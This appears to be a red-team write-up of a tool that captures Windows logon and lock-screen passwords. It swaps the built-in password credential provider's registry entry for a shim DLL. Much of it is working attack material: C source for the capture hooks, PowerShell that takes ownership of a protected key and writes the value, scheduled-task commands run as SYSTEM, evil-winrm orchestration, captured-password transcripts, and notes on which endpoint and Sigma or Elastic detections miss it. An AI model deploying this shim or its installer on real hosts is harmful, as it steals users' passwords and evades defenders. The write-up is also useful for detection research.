# One Registry Value: Capturing Windows Logon Passwords Through the Built-in Credential Provider

**TL;DR**

- **What is captured, and where.** The passwords that users type at the RDP logon screen and at the lock screen of a Windows host, in plain text, in `C:\Windows\Temp\cp.log`.
- **What it needs.** Local administrator rights on the host, and for RDP a connection with Network Level Authentication (NLA) disabled. No provider is registered: one registry value changes and one DLL appears.
- **Where it was tested.** Windows Server 2019 (build 17763), Windows 10 Pro (build 19045) and Windows Server 2016 (build 14393). Kaspersky Endpoint Security 12.12.0.522 with Kaspersky Security Network (KSN) off, and Microsoft Defender with cloud protection off, recorded nothing. We have no run with either on, and we claim nothing about that state.


*Authorized use only: "This tool captures the passwords that users type at the logon screen of a Windows host. Use it only in penetration tests, red team engagements and security research on systems where you have written permission to do so. Capturing passwords without such permission is a crime. You are responsible for your use of the tool." 

## Why capture at the logon screen

A password typed at the logon screen exists in clear text inside the logon UI, before LSASS sees it. That is the whole idea. A shim that stands in for the password provider receives the password through a documented interface, with no hook and no access to the memory of another process.

The starting point is an RDP host on which the operator already has administrator rights and can run commands. The goal is user passwords in clear text. LSASS is left alone: with LSA protection or Credential Guard, reading it may be impossible, and on some engagements it is out of bounds from the start. The shim never goes near LSASS, so neither should matter; we did not test it with either on.

Microsoft draws the line plainly: "Credential providers aren't enforcement mechanisms; they're used to gather and serialize credentials." [5] Gathering a password means holding it unencrypted for a moment inside `LogonUI.exe`.

The idea is old. Tyler Wrightson described a capturing provider in 2012. [6] The Windows SDK has a sample that wraps the built-in one, and Mimikatz ships a provider of its own. [7] [8] All of them register a new provider under a new class ID. We register nothing: we point the registration of the built-in password provider at a shim, and the shim forwards every call.

This is not a vulnerability. Microsoft places administrators inside the trusted computing base: "Administrative processes and users are considered part of the Trusted Computing Base (TCB) for Windows". The same entry covers "registry tampering with HKEY_LOCAL_MACHINE and any attack where the attacker has Local or Domain Administrator access". [9] Administrator rights are a hard requirement of this technique.

ATT&CK has no sub-technique for it: T1556 lists nine, and none describes a credential provider. [10] We map the tool to T1556 and five other techniques. That mapping is analytical.

## How a password reaches LSASS

The logon screen and the lock screen are one process, `LogonUI.exe`. It authenticates nothing. It loads the registered credential providers, COM servers that run inside its own process, asks them for the tiles to draw and takes serialized credentials back. Microsoft's documentation gives the chain in five steps. [5] [11]

1. Winlogon starts LogonUI: "Winlogon always starts the process Logon UI after it receives a secure attention sequence event".
2. LogonUI asks every registered provider for its tiles. For each one, COM reads the `InprocServer32` value under the provider's class ID (CLSID, the GUID that names a COM class), loads the DLL named there and creates the provider object. That one value decides which DLL it is.
3. The user types a password into the tile.
4. LogonUI calls `GetSerialization` on the credential object, "in response to an attempt to submit this credential to the underlying authentication engine", and gets a `CREDENTIAL_PROVIDER_CREDENTIAL_SERIALIZATION` structure holding a binary blob. [12]
5. Winlogon takes the blob to LSA. For the logon and unlock scenarios the documentation says: "The credential information should be packed into a binary stream and transmitted to Winlogon and eventually LSA." [12]

For a password logon the blob is a `KERB_INTERACTIVE_LOGON`: a message type, then three `UNICODE_STRING` values named `LogonDomainName`, `UserName` and `Password`. [13] A `UNICODE_STRING` is a counted UTF-16 string, and its buffer may sit anywhere next to the structure, so each of the three carries an offset. The MSV1_0 counterpart describes the field without euphemism: "UNICODE_STRING that contains the user's plaintext password". [14] The clear password crosses this interface by design.

![Figure 1](figures/fig1_password_path.png)

*Figure 1 - The path of a typed password from the logon screen to LSA, and where the shim sits.*

Step 2 is the opening. The built-in password provider is the COM class `CLSID_PasswordCredentialProvider`, and COM finds its DLL through one value, `HKLM\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32`. The factory value differs by OS. On host-b and host-c it is `%SystemRoot%\system32\credprovs.dll`, type `REG_EXPAND_SZ`. On host-a it is `C:\Windows\system32\credprovs.dll`, type `REG_SZ`. The owner of the key is `NT SERVICE\TrustedInstaller` on all three hosts. The access list we recorded on host-c grants SYSTEM and Administrators read access and nothing more.

![Figure 2](shots/R02_factory_state.png)

*Figure 2 - The factory value and the owner of the key on host-a, before the install.*

NLA closes that opening for RDP, so the tool wants it disabled. Microsoft defines it as a method that "completes user authentication before you establish a Remote Desktop connection and the logon screen appears". [15] The client passes the credentials itself, and there is no logon screen to type into. We did not test a capture with NLA enabled.

We wrote that the blob carries the password. In our logs it did not, at least not in a form we could read. The shim dumps the first 256 bytes of every blob, and we decoded the saved dumps. The layout was the one the code expects: `msgType` 2 for a logon and 7 for an unlock, then the three strings with their offsets. Domain and user were readable. The password field never held what the user had typed. Of 30 distinct blobs from 13 run folders, on all three OS versions, 18 held a value starting with `@@D` in that field and 12 had it empty. We did not trace what that format is or where Windows turns it back into the password.

The clear password arrives one step earlier. We missed it at first: our first shim parsed only `GetSerialization` and waited for the password in the blob. Every change in a text field reaches the credential object through `SetStringValue`, a method that exists to "update the text for a CPFT_EDIT_TEXT fields as the user types in them". [16] The password appeared once we added this second point.

We cannot vouch for a third route. `SetSerialization` is the call by which LogonUI hands a provider credentials that were serialized elsewhere. A readable password from that blob becomes a `CAP|pass|` line, and `cp-log` labels the logon `auto-logon`. No saved run of the current shim shows it. A note from early October 2026 says we saw one then, with NLA not required, but the logs of those runs were not kept. A control with the current shim ran on 11 December and left no transcript either. Count that route as unverified.

## Lab

Three hosts, all with RDP enabled (Table 1). NLA was off on host-a and host-c from the start; on host-b it was required, and we turned it off on 11 December. The tool ran from Kali over WinRM. On host-a and host-b we also ran the same lines on the host without the orchestrator, in an elevated PowerShell of an RDP session on host-a and in a remote PowerShell session on host-b. We stopped KSN, the cloud service of Kaspersky Endpoint Security, on both Kaspersky hosts; the Defender host had cloud protection off (`MAPSReporting=0`). Addresses and account names are placeholders throughout the repository.

Table 1 - The lab hosts.

| Host | Address | OS | Protection | NLA |
|---|---|---|---|---|
| host-a | 192.168.1.20 | Windows Server 2019 Datacenter Evaluation, build 17763 | Kaspersky Endpoint Security 12.12.0.522 with the EDR components; HIPS stopped; KSN off | off |
| host-b | 192.168.1.30 | Windows 10 Pro, build 19045, Russian | Kaspersky Endpoint Security 12.12.0.522; HIPS running; KSN off; Sysmon 15.21 with the SwiftOnSecurity configuration | off; required until we turned it off on 11 December |
| host-c | 192.168.1.10 | Windows Server 2016 Standard, build 14393 | Microsoft Defender (platform 4.18.2001.7, engine 1.1.26110.6, signatures 1.465.15.0): real-time, behavior and IOAV protection on, cloud protection off, no exclusions | off |

## New provider or in place?

Every public implementation we found adds a provider. None replaces the built-in one where it stands.

Table 2 - Public implementations that capture credentials at the logon screen, and what they leave on the host.

| Who, when | How it works | What stays on the host |
|---|---|---|
| Tyler Wrightson, leetsys, 2012 [6] | Registers a provider under a new GUID, wraps the built-in one and filters the built-in tile out; captures in `SetStringValue` | New keys in the provider list and in the filters; the registration of the built-in provider untouched |
| Windows SDK sample, `SampleWrapExistingCredentialProvider` [7] | Official wrapper around the built-in provider, installed by `Register.reg` | A new CLSID |
| Mimikatz, `mimilib/kcredentialprovider.c` [8] | Registers its own CLSID, creates the built-in provider with `CoCreateInstance`, patches `GetSerialization` in the vtable of the credential object | A new CLSID and a patch in memory |
| LogonStealer, 13 October 2026 [17] | Registers its own CLSID and hooks `CredProvDataModel.dll` | A new CLSID and hooks |
| Malware Resurrector, 20 September 2026 [18] | Registers its own CLSID to persist inside LogonUI | A new CLSID; no password capture |
| GINA stub: leetsys, 2013, and an SDK sample [19] | Swaps the DLL that Winlogon loads for one that proxies `msgina.dll` | The same shape, for Windows 2000 and XP |

We did not find a public description of an in-place replacement of the built-in provider's registration, in three searches that were limited by quotas and filters, so this is no proof of novelty. Nor could we confirm from primary sources any malware in the wild that uses a credential provider.

Table 3 - Registering a new provider against replacing the built-in one in place.

| | New provider, registered | Built-in provider, replaced in place |
|---|---|---|
| What changes on the host | A new CLSID under `HKLM\SOFTWARE\Classes\CLSID`, a new entry in the provider list or a filter that hides the built-in tile, and a DLL | One value, `InprocServer32` of the built-in password provider. One DLL, `C:\Windows\System32\cplog2.dll`. Three backup files in `C:\Windows\Temp`. The owner and the access list of that key |
| What the user sees | One tile more, or the built-in tile gone | The same tile and the same list of providers. Logon and unlock work as before |
| Where the public rules look | Here | Only in the generic registry rules |

By their text, the Sigma and Elastic rules miss our write. Sigma's rule for the provider list is scoped to `CurrentVersion`. Its rule for built-in CLSIDs does not list the password provider. Elastic wants `InprocServer32` under `\Users` or `\ProgramData`, or the file `scrobj.dll`. [1] [2] The Sysmon configurations are different. SwiftOnSecurity has a rule on `InprocServer32\(Default)`, and sysmon-modular one on any value under `Software\Classes\CLSID`; the stock SwiftOnSecurity configuration recorded our write as event 13 on host-b. We did not run sysmon-modular. [3] [4] None of them compares the module behind a built-in provider with its factory value.

In place, nothing is registered: LogonUI asks for the same CLSID, COM resolves it to the same key, and the DLL named there is ours. The signature of that DLL was no obstacle in what we saw.

The shim carries a self-signed certificate, and the installer adds nothing to the certificate stores of the host. LogonUI loaded it on all three hosts. A note from October says that a build without any signature loaded too, in the mode with its own CLSID; the logs of those runs were not kept. We did not load an unsigned shim in place.

Microsoft discourages exactly this. Wrapping a system credential provider "isn't recommended because it can lead to problematic behavior". [11] The page names the failure that matters here: an update can change the built-in provider so that it conflicts with the shim, "even preventing the user from accessing their device". That did not happen to us, in runs that lasted minutes. It is why the rollback is part of the tool, and why the trap should stay installed for as short a time as possible.

## Implementation

The shim is `cplog2.dll`, built from `cplog.c`: 354 lines of C, compiled with clang for `x86_64-w64-mingw32`. The installer `cp_mode3c.ps1` and the rollback `cp_rollback_all.ps1` are plain PowerShell and run as SYSTEM. `trap_rdp.py`, the orchestrator, runs on Kali.

What it needs:

- **Administrator rights on the host, or SYSTEM.** The change is a write to HKLM, and the key belongs to TrustedInstaller.
- **A token that is not filtered on the host.** UAC filters the token of a local account over WinRM until `LocalAccountTokenFilterPolicy` is 1. We did not test a local account over WinRM; the operator was a domain account with local administrator rights.
- **NLA disabled, for capture over RDP.** We did not test it with NLA enabled.
- **An x64 Windows.** The shim is built for x64 only; we did not test 32-bit Windows or Windows 11. Only the password provider is replaced, so a PIN or a smart card should keep working, which we did not test either.
- **On Kali, Python 3 and `evil-winrm` 3.5.**

### The shim: two wrapper objects and no hooks

When COM loads the shim in place of `credprovs.dll`, LogonUI asks it for the class object of `CLSID_PasswordCredentialProvider`. `DllGetClassObject` accepts. It returns a class factory, whose `CreateInstance` loads the built-in password provider and wraps it.

It has to load it directly: `CoCreateInstance` would resolve the same CLSID, find the shim again and recurse. The comment above `load_inner` says so: "CoCreateInstance would recurse into us". The installer writes the load path into the first line of `C:\Windows\Temp\cp_real.txt`; the shim reads it and asks that DLL for its own class factory (`cplog.c`, lines 276–295):

```
        HMODULE m = LoadLibraryW(path);
        if (m) {
            typedef HRESULT(WINAPI *PGCO)(REFCLSID, REFIID, void **);
            PGCO g = (PGCO)GetProcAddress(m, "DllGetClassObject");
            IClassFactory *fac = NULL;
            if (g && SUCCEEDED(g(&CLSID_PasswordCredentialProvider, &IID_IClassFactory, (void **)&fac))) {
                HRESULT hr = fac->lpVtbl->CreateInstance(fac, NULL, &IID_ICredentialProvider, (void **)out);
                fac->lpVtbl->Release(fac);
                if (SUCCEEDED(hr)) {
                    log_line("CP|inner direct-loaded: %ls", path);
                    return TRUE;
                }
                log_line("CP|inner CreateInstance hr=0x%08lx", (unsigned long)hr);
            } else {
                log_line("CP|inner GCO factory failed");
            }
        } else {
            log_line("CP|LoadLibrary failed: %ls gle=%lu", path, (unsigned long)GetLastError());
        }
    }
```

Every saved log shows this path taken. Each has the line `CP|inner direct-loaded`, and none has a line from the `CoCreateInstance` fallback.

Two objects do the wrapping. `WrapProv` implements `ICredentialProvider`, the interface LogonUI uses to enumerate tiles. `WrapCred` implements `ICredentialProviderCredential`, one instance per tile. Both forward every method to the built-in provider, except in three cases. In COM each method is an entry in the object's vtable, a table of function pointers, so a wrapper is only an object with a table of its own.

The first case is `SetStringValue`. The shim notes which fields the built-in provider declares as `CPFT_PASSWORD_TEXT` and logs each value typed into one of them, keeping the last (`cplog.c`, lines 126–137):

```
static HRESULT STDMETHODCALLTYPE wc_SetStringValue(ICredentialProviderCredential *s, DWORD a, LPCWSTR b)
{
    for (int i = 0; i < g_pwdFieldCount; i++) {
        if (a == g_pwdFields[i] && b && b[0]) {
            int wl = lstrlenW(b); if (wl > 250) wl = 250;
            lstrcpynW(g_lastTyped, b, 256);
            log_wide("CAP|typed", (const BYTE *)b, (USHORT)(wl * 2));
            break;
        }
    }
    return WC(s)->inner->lpVtbl->SetStringValue(WC(s)->inner, a, b);
}
```

In one saved run on host-b this produced 32 `CAP|typed|` lines. The saved logs of all three builds hold these lines. The author of LogonStealer writes that on Windows 11 "SetStringValue is never called for password input" [17].

The second case is `GetSerialization`. The shim writes the last typed value as `CAP|pass-submit|<value>` before it calls the built-in provider, so a mistyped password is logged too (`cplog.c`, lines 151–157):

```
    WrapCred *self = WC(s);
    if (g_lastTyped[0]) {
        log_wide("CAP|pass-submit", (const BYTE *)g_lastTyped, (USHORT)(lstrlenW(g_lastTyped) * 2));
        g_lastTyped[0] = 0;
    }
    HRESULT hr = self->inner->lpVtbl->GetSerialization(self->inner, pcpgsr, pcpcs,
                                                       ppszOptionalStatusText, pcpsiOptionalStatusIcon);
```

When the call succeeds and the response is `CPGSR_RETURN_CREDENTIAL_FINISHED`, the shim also parses the blob and writes `CAP|domain|`, `CAP|user|`, `CAP|pass|` and a `CAP|hex|` line. That part produced the `@@D` values described above. The third case is `SetSerialization`: there the shim only logs the blob that LogonUI hands in, the first block of the log in part 1. Interfaces the shim does not know, such as `ICredentialProvider2`, pass through in `QueryInterface`, unseen by the shim. Every record goes to `C:\Windows\Temp\cp.log` with a local timestamp: `CP|` lines are the shim's own events, `CAP|` lines are captured data.

The shim has weak points. The log file is written inside `DllMain`, under the loader lock, and `log_kerb_blob` reads the fields at 0x28 and 0x30 before the size check that covers them. The list of password field IDs is never reset between providers, and the log has no size limit: on host-c we found a `cp.log` of 249,591,646 bytes.

### The installer: checks and backups first, state changes last

`cp_mode3c.ps1` defaults to `DryRun`, which writes only a report with the plan. The exit code is 0 on success; from 1 to 9 it names the exact reason the script stopped.

Before it changes anything, it reads the key: the value with environment variables left unexpanded, its type, the owner and the full security descriptor. It stops with exit code 2 if the trap is already installed, and with 3 if the source DLL is missing or under 100,000 bytes. Exit code 9 means it cannot derive the path under which the shim will load the built-in provider. Then come three backups, one each for the owner, the access list and the original value; an existing backup is left alone. The state changes come last, each one checked.

Ownership comes first. The key belongs to TrustedInstaller, and SYSTEM and Administrators have read access only. The script enables `SeTakeOwnershipPrivilege`, the privilege that makes a token the owner of an object it cannot write. It then opens the key with the `TakeOwnership` right alone and sets the owner to SYSTEM (`cp_mode3c.ps1`, lines 426–435):

```
    $k = Open-KeyWith ($Rr::TakeOwnership)
    if (-not $k) { throw $OpErr }
    $acl = $k.GetAccessControl()
    if ([string]$acl.GetOwner($SidT).Value -ne $SidSystem) {
        $acl.SetOwner($sidObj)
        $k.SetAccessControl($acl)
    }
    $k.Close(); $k = $null
    Read-ProviderKey
    if ($KOwnerSid -ne $SidSystem) { throw ('owner is ' + $KOwnerName) }
```

Next it reopens the key with the `ChangePermissions` right and adds one explicit access entry, `SYSTEM FullControl`. It copies the DLL to `C:\Windows\System32\cplog2.dll` and compares the sizes. Then it writes the value, after checking that the target exists (`cp_mode3c.ps1`, lines 483–488):

```
    # the key must never point at a missing dll: check the target right before the write
    if (-not (Test-Path -LiteralPath $DstDll -PathType Leaf)) { throw 'target dll missing' }
    $k = $Hklm.OpenSubKey($Sub, $true)
    if (-not $k) { throw 'provider key not found' }
    $k.SetValue('', $NewVal, [Microsoft.Win32.RegistryValueKind]::String)
    $k.Close(); $k = $null
```

The value goes back through a read and a comparison, with exit code 8 on any difference. One detail to know: the installer always writes `REG_SZ`, even on hosts whose factory type is `REG_EXPAND_SZ`. The rollback restores the type from the backup.

### The rollback: the backups first, the factory value as a fallback

`cp_rollback_all.ps1` also defaults to `DryRun`. It puts the value and the type back from lines 2 and 3 of `cp_real.txt`, or to the factory default `%SystemRoot%\system32\credprovs.dll` when no usable backup exists. The owner and the access list come from the two other backups. It removes the shim, `cp.log`, the backups, the task `HealthChk`, the signing certificate of the tool if it is in the stores of the host, and itself last. Its exit code is the number of problems left.

One rule in that order matters. `cp_real.txt` is deleted only when no `cplog*.dll` is left and the key no longer points at one: a live shim reads that file to find the built-in provider. Delete it by hand while the shim is loaded and the logon screen of the host breaks.

A logon or lock screen that is open when the rollback runs keeps the shim loaded; `DllCanUnloadNow` always answers `S_FALSE`. The rollback sees it with `tasklist /m cplog2.dll`, returns 1 and names the process. On host-c it happened exactly so; "What surprised us" has the run. Close open screens before the rollback, and read the loot before it.

### The orchestrator: WinRM, then a scheduled task as SYSTEM

![Figure 3](figures/fig2_run_sequence.png)

*Figure 3 - One run from Kali: WinRM, the `HealthChk` task, the registry, the RDP client, LogonUI and `cp.log`.*

`trap_rdp.py` speaks to the host through `evil-winrm` on WinRM port 5985, one session per group of commands. This is not in-memory execution. The files reach the disk, and the scripts run as SYSTEM through a scheduled task. The upload of the shim and the installer is checked by size and retried up to three times.

`cp-trap` creates the task `HealthChk` with the installer as its action and runs it. It reads the report and checks the key, the owner, the access list and the files. Then it removes the task, the report and the uploads. On host-c it returned rc=0 in 13 seconds with seven checks passed.

Reconnecting to an existing RDP session types no password. Hence `cp-force`: it locks the session of a user with an interactive task that runs `rundll32.exe user32.dll,LockWorkStation`. `cp-log` parses `cp.log` into a table of time, `domain\user`, password and how it was typed. `cp-rollback` does what `cp-trap` does, with the rollback script in place of the installer.

The exit codes: `cp-trap` 0 installed, 3 already installed, 1 not installed; `cp-force` 0 locked, 2 session disconnected, 1 no session; `cp-rollback` 0 clean, 1 something left.

## Proof, part 1: from Kali

Everything in this part ran on host-a on 16 December 2026 with the repository as published (`trap_rdp.py`). The operator worked over WinRM as `lab\admin`. The account at the logon screen was `laboperator`, a local account of host-a with local administrator rights. We had stopped KSN and HIPS on that host, and the KES event log holds no record from the first command to the last. Every command ran with `--log-dir`, so that each run kept its own log; the notice it prints is cut from the transcripts below. Names and addresses are the conditional ones of the repository. The pictures of both parts come from several passes on the same host in the same afternoon; each pass went install, logon, lock, rollback, so the clock times differ from one picture to the next.

### Sessions

```bash
python3 trap_rdp.py -h 192.168.1.20 -u admin -p 'PASS' -d lab.local sessions
```

![Figure 4](shots/R01_sessions.png)

*Figure 4 - `sessions` from Kali: what exists on host-a before the run.*

One session: the console of the administrator, active since December 7. The last column names the session that `cp-force` would lock. Ours has to be another one.

### Install

```bash
python3 trap_rdp.py -h 192.168.1.20 -u admin -p 'PASS' -d lab.local cp-trap
```

![Figure 5](shots/R03_cp-trap.png)

*Figure 5 - `cp-trap` from Kali: the key before and after, seven checks passed, rc=0.*

```
cp-trap on 192.168.1.20 as lab.local\admin
TRAP INSTALLED in 14 s: the password provider of the host now points at the shim

Provider key
  before   C:\Windows\system32\credprovs.dll   REG_SZ   owner NT SERVICE\TrustedInstaller
  now      C:\Windows\System32\cplog2.dll   REG_SZ   owner NT AUTHORITY\SYSTEM

Checks after the install
  [+] key            points at the shim
  [+] shim           complete: 349728 bytes, same as the master copy on Kali
  [+] real provider  C:\Windows\system32\credprovs.dll is in place (the shim loads it)
  [+] NLA            not required (UserAuthentication=0): the logon goes through the logon screen
  [+] backups        written for cp-rollback (the 3 files below)
  [+] own files      deleted: cp3c_out.txt, cplog2_signed.dll, cp_mode3c.ps1
  [+] task HealthChk deleted: no 23:59 trigger is left

Left on the host while the trap is installed
  [+] shim           C:\Windows\System32\cplog2.dll - it must stay
  [+] backups        C:\Windows\Temp\cp_real.txt, C:\Windows\Temp\cp_owner_backup.txt,
                     C:\Windows\Temp\cp_acl_backup.txt - they must stay
  [i] loot           C:\Windows\Temp\cp.log appears after the first logon through the screen

Next
  1. wait for a NEW logon through the logon screen (a reconnect of an existing session is not
     enough) or lock a session with cp-force
  2. read the logons: cp-log

==> TRAP INSTALLED (rc=0). Next: wait for a new logon, then cp-log.
```

Fourteen seconds. The installer ran as SYSTEM through the task `HealthChk`, and the seven checks of the tool passed; the task and the two uploads are gone already.

### The host after the install

For the pictures taken on the host we opened an elevated PowerShell in the RDP session of `laboperator`. Figure 2 showed the key before the install. Now:

```powershell
reg query "HKLM\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32" /ve
(Get-Acl 'Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32').Owner
Get-ChildItem C:\Windows\System32\cplog2.dll, C:\Windows\Temp\cp_*.txt | Select-Object FullName, Length
```

![Figure 6](shots/R4_after_install.png)

*Figure 6 - The key, its owner, the shim and the three backups on host-a after the install.*

The value is the shim, the owner is SYSTEM, and the three backups are 619, 29 and 78 bytes.

### A user logs on

An RDP client without NLA gets the logon screen of the host. This is the real one, with the password typed and not yet submitted:

![Figure 7](shots/R05_logon_screen.png)

*Figure 7 - The logon screen of host-a as an RDP client without NLA shows it: the account, the password typed and not yet submitted.*

`laboperator` typed the password and got a desktop. Nothing on the screen looked different.

### What the shim wrote

Back on the host, in the same PowerShell:

```powershell
Get-Content C:\Windows\Temp\cp.log -Tail 24
```

![Figure 8](shots/R6_capture_log_on_host.png)

*Figure 8 - What the shim wrote, read on the host: each change of the password field, the submitted value, the blob.*

Three things to read there. The first block is `SetSerialization` with a 112-byte blob: domain and user, and an empty password. The RDP client handed on the account name it had been given; the password field in that blob is empty. Then the field fills up, one `CAP|typed|` line for every character: `P`, `Pa`, `Pass`, and so on. When the password is complete the shim writes `CAP|pass-submit|` with the typed value before it asks the built-in provider to serialize. The blob that comes back, 226 bytes, has the domain and the user in clear text and the `@@D` value in the password field, as in "How a password reaches LSASS".

From Kali, the same log as a table:

```bash
python3 trap_rdp.py -h 192.168.1.20 -u admin -p 'PASS' -d lab.local cp-log
```

![Figure 9](shots/R07_cp-log.png)

*Figure 9 - `cp-log` from Kali: one logon, typed at the screen, the password in plain text.*

```
cp-log on 192.168.1.20 as lab.local\admin
1 LOGON CAPTURED in C:\Windows\Temp\cp.log - the passwords are in plain text

  TIME      USER                       PASSWORD  HOW
  05:45:42  HOST-A\laboperator  Passw0rd  typed at the screen

==> 1 LOGON CAPTURED: 1 TYPED AT THE SCREEN (rc=0).
```

### Lock the session

A reconnect types no password, as the help of the tool says. So the session gets locked:

```bash
python3 trap_rdp.py -h 192.168.1.20 -u admin -p 'PASS' -d lab.local cp-force host-a\laboperator
```

![Figure 10](shots/R08_cp-force.png)

*Figure 10 - `cp-force` from Kali locks the session of the user.*

![Figure 11](shots/R08_lock_screen.png)

*Figure 11 - The lock screen of host-a after `cp-force`. While it is open, `LogonUI.exe` holds the shim.*

The tool found the session by the account name, ran `rundll32.exe user32.dll,LockWorkStation` in it through a one-off interactive task, and deleted the task. With the lock screen up, the shim had a holder: `LogonUI.exe` pid 4396 in session 2, the session of `laboperator`. Over WinRM at that moment:

```
Image Name                     PID Modules
========================= ======== ============================================
LogonUI.exe                   4396 cplog2.dll
```

That is the state to look for before a rollback. Signed in and unlocked, the same session answered "No tasks are running which match the specified criteria": on this host the shim is held while a logon or lock screen is open.

### The password comes back

The user typed the password on the lock screen. One more `cp-log`:

![Figure 12](shots/R09_cp-log.png)

*Figure 12 - `cp-log` after the unlock: a second line for the same account.*

```
cp-log on 192.168.1.20 as lab.local\admin
2 LOGONS CAPTURED in C:\Windows\Temp\cp.log - the passwords are in plain text

  TIME      USER                       PASSWORD  HOW
  05:45:42  HOST-A\laboperator  Passw0rd  typed at the screen
  05:46:26  HOST-A\laboperator  Passw0rd  typed at the screen

==> 2 LOGONS CAPTURED: 2 TYPED AT THE SCREEN (rc=0).
```

### Roll back

The session of `laboperator` was logged off first, so that no open screen held the shim.

```bash
python3 trap_rdp.py -h 192.168.1.20 -u admin -p 'PASS' -d lab.local cp-rollback
```

![Figure 13](shots/R10_cp-rollback.png)

*Figure 13 - `cp-rollback` from Kali: the key back to its factory value, nothing left, rc=0.*

```
cp-rollback on 192.168.1.20 as lab.local\admin
[!] LOOT: C:\Windows\Temp\cp.log holds 2 captured logons. cp-rollback DELETES this file.
    Not read yet? Press Ctrl+C now and run cp-log.

ROLLBACK COMPLETE in 13 s

Provider key
  before   C:\Windows\System32\cplog2.dll   REG_SZ   owner NT AUTHORITY\SYSTEM
  now      C:\Windows\system32\credprovs.dll   REG_SZ   owner NT SERVICE\TrustedInstaller
  source   from the backup cp_real.txt; owner and DACL from the backups

Checks after the rollback
  [+] key            value, type and owner as expected; DACL matches the backup (12 entries)
  [+] files          nothing left: 27 known file names of the tool checked
  [+] tasks          HealthChk, SysLock: none
  [+] shim           deleted, no process holds it
  [+] certificate    not in Root, not in TrustedPublisher
  [+] host script    OK, 0 problems (NLA untouched, CAPI2 log untouched, no keys of earlier versions
                     left)

Removed from the host (7 files)
  loot        cp.log (2 captured logons)
  shim        cplog2.dll
  backups     cp_real.txt, cp_acl_backup.txt, cp_owner_backup.txt
  other files cp_rb_out.txt, cp_rollback_all.ps1

Left on the host: nothing

  [i] The Windows event logs keep records of the run (Task Scheduler, PowerShell, RDP, WinRM).

==> ROLLBACK COMPLETE - NO TRACES LEFT (rc=0).
```

Its last line is its own wording; the event logs keep the run, as the OPSEC section shows.

Checked from the host, in a new PowerShell of the test account:

```powershell
reg query "HKLM\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32" /ve
(Get-Acl 'Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32').Owner
Test-Path C:\Windows\System32\cplog2.dll, C:\Windows\Temp\cp.log, C:\Windows\Temp\cp_real.txt, C:\Windows\Temp\cp_owner_backup.txt, C:\Windows\Temp\cp_acl_backup.txt
schtasks /query /tn HealthChk
tasklist /m cplog2.dll
```

![Figure 14](shots/R11_after_rollback.png)

*Figure 14 - After `cp-rollback`, in a PowerShell on the host: the factory value, TrustedInstaller as the owner, five paths absent.*

## Proof, part 2: on the host

The second model has no orchestrator: the operator can run commands on the host and nothing more. Three files go to `C:\Windows\Temp`, by any way that leaves the bytes unchanged (`cplog2_signed.dll`, `cp_mode3c.ps1`, `cp_rollback_all.ps1`), and the SHA-256 of each on the host equals the one on Kali. The scripts change state as SYSTEM, so they run through a one-off task. The account is the same `laboperator`, in an elevated PowerShell of its RDP session.

KES scanned the three files on demand before anything ran:

```
2026-12-16 03:53:52   C:\Windows\Temp\cplog2_signed.dll   ok (iChecker)
2026-12-16 03:53:52   C:\Windows\Temp\cp_mode3c.ps1   ok
2026-12-16 03:53:52   C:\Windows\Temp\cp_rollback_all.ps1   ok
; Total detected:      0
```

### The files

```powershell
Get-ChildItem C:\Windows\Temp\cplog2_signed.dll, C:\Windows\Temp\cp_mode3c.ps1, C:\Windows\Temp\cp_rollback_all.ps1 | Get-FileHash -Algorithm SHA256
```

![Figure 15](shots/L1_files_and_hashes.png)

*Figure 15 - The three files in `C:\Windows\Temp` and their SHA-256, in a PowerShell on the host.*

### Install, by task

```powershell
schtasks /create /tn HealthChk /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:/Windows/Temp/cp_mode3c.ps1 -Mode Install" /sc once /st 23:59 /ru SYSTEM /f
schtasks /run /tn HealthChk
Start-Sleep -Seconds 6
Get-Content C:\Windows\Temp\cp3c_out.txt
```

![Figure 16](shots/L2_install_by_task.png)

*Figure 16 - The install by the task `HealthChk`: the report of the installer ends with `exit: 0`.*

Its line `new:` names the shim in System32.

### The key, and the leftovers of the install

```powershell
reg query "HKLM\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32" /ve
schtasks /delete /tn HealthChk /f
Remove-Item -LiteralPath 'C:\Windows\Temp\cp3c_out.txt','C:\Windows\Temp\cplog2_signed.dll','C:\Windows\Temp\cp_mode3c.ps1' -Force -ErrorAction SilentlyContinue
```

![Figure 17](shots/L3_value_and_cleanup.png)

*Figure 17 - The key points at the shim; the task and the uploads are removed by hand.*

### Lock, by task

```powershell
quser
schtasks /create /tn SysLock /tr "rundll32.exe user32.dll,LockWorkStation" /sc once /st 23:59 /ru host-a\laboperator /it /f
schtasks /run /tn SysLock
schtasks /delete /tn SysLock /f
```

![Figure 18](shots/L4_lock_by_task.png)

*Figure 18 - `quser`, then the task `SysLock`: created, run and deleted.*

The task ran in the session of the user, locked it once and was deleted. The lock screen is the one of part 1, and the user typed the password on it. This frame comes from another pass of the day, so its clock time differs from the frames before it.

### The line in the log

```powershell
Select-String -Path C:\Windows\Temp\cp.log -Pattern 'CAP\|pass-submit\|'
```

![Figure 19](shots/L5_password_line_in_log.png)

*Figure 19 - The line the shim wrote when the password was typed on the lock screen.*

### Rollback, by task

The user is signed in again, the same PowerShell:

```powershell
schtasks /create /tn HealthChk /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:/Windows/Temp/cp_rollback_all.ps1 -Mode Rollback" /sc once /st 23:59 /ru SYSTEM /f
schtasks /run /tn HealthChk
Start-Sleep -Seconds 12
Get-Content C:\Windows\Temp\cp_rb_out.txt
```

![Figure 20](shots/L6_rollback_by_task.png)

*Figure 20 - The rollback by the task `HealthChk`: `result: OK`, `problems: 0`, `exit: 0`.*

On this host no screen held the shim at that moment. On host-c an open lock screen did, and the rollback returned 1 there; "What surprised us" has that story.

### The host after the rollback

```powershell
Remove-Item -LiteralPath 'C:\Windows\Temp\cp_rb_out.txt' -Force -ErrorAction SilentlyContinue
